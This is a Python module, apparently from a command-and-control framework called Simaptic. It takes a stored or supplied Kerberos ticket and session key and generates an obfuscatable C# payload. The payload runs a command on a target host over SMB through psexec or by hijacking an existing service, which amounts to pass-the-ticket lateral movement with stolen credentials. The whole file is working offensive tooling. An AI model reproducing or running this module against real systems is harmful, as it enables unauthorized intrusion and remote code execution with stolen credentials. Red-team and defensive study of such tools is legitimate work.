from sqlalchemy import select

from simaptic.server.core.db import models
from simaptic.server.core.db.base import SessionLocal
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.core.module_service import ObfuscationSnapshot


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = dict(context.params)

        credential_id = params.get("CredentialID", "").strip()
        raw_ticket = params.get("Ticket", "").strip()
        raw_session_key = params.get("SessionKey", "").strip()

        if not credential_id and not raw_ticket:
            raise ModuleValidationException(
                "Either CredentialID or Ticket must be provided."
            )

        ticket_b64 = ""
        session_key = ""

        if credential_id:
            with SessionLocal() as db:
                cred = db.scalars(
                    select(models.Credential).where(
                        models.Credential.id == int(credential_id)
                    )
                ).first()

                if not cred:
                    raise ModuleValidationException(
                        f"Credential {credential_id} not found."
                    )

                if cred.credtype != "krb_ticket":
                    raise ModuleValidationException(
                        f"Credential {credential_id} is type '{cred.credtype}', "
                        "expected krb_ticket."
                    )

                password = (cred.password or "").strip()
                if password.startswith("{"):
                    raise ModuleValidationException(
                        "Credential appears to be a tgtdelegation JSON envelope "
                        "(AP-REQ wrapping a TGT). Use Rubeus asktgs to exchange "
                        "it for a service ticket first."
                    )

                if not password:
                    raise ModuleValidationException(
                        f"Credential {credential_id} has no ticket data "
                        "(empty password field)."
                    )

                ticket_b64 = password

                if cred.notes:
                    paired = db.scalars(
                        select(models.Credential)
                        .where(
                            models.Credential.credtype == "krb_session_key",
                            models.Credential.notes == cred.notes,
                        )
                        .order_by(models.Credential.id.desc())
                    ).first()
                    if paired:
                        session_key = (paired.password or "").strip()
        else:
            ticket_b64 = raw_ticket
            session_key = raw_session_key

        # Pass each parameter as a separate positional value — the standard
        # Simaptic C# module convention (one key per args[N] slot).
        #
        # generate_script_csharp drops any param whose value is empty, which
        # would shift later positional args. Use a single-space placeholder for
        # optional fields that may be blank; the C# side trims each arg before use.
        def _v(val):
            """Return *val* if truthy, else a single space (never empty)."""
            return val or " "

        params_dict = {
            "DotNetVersion": params.get("DotNetVersion", "Net40"),
            "ticket": ticket_b64,
            "sessionKey": _v(session_key),
            "target": params.get("Target", ""),
            "command": params.get("Command", "whoami"),
            "method": params.get("Method", "psexec"),
            "serviceName": _v(params.get("ServiceName", "")),
            "modifyService": params.get("ModifyService", "SensorService"),
            "cleanup": params.get("Cleanup", "selective"),
            "port": params.get("Port", "445"),
        }

        return context.main_menu.modulesv2.generate_script_csharp(
            module=context.module,
            params=params_dict,
            obfuscation_config=ObfuscationSnapshot(
                enabled=context.obfuscate, command=context.obfuscation_command
            ),
        )
